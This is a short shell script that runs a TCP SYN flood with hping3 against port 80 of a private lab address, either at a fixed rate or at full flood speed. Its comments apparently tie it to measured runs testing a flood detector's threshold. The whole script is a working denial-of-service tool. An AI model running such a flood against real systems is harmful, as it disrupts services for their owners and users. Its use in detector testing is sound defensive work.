#!/bin/sh
# TCP SYN flood (MUST). Usage: synflood.sh [seconds] [rate|flood]
# Measured runs use a fixed 1,000 SYN/s (10x the threshold) so Scapy keeps up (Gaps table #12);
# "flood" = hping3 --flood (as fast as possible) for the one stress run.
SECS=${1:-10}; RATE=${2:-1000}; TARGET=${3:-172.16.0.66}
if [ "$RATE" = "flood" ]; then
  exec timeout "$SECS" hping3 -S -p 80 --flood "$TARGET"
fi
exec timeout "$SECS" hping3 -S -p 80 -i u$((1000000 / RATE)) "$TARGET"
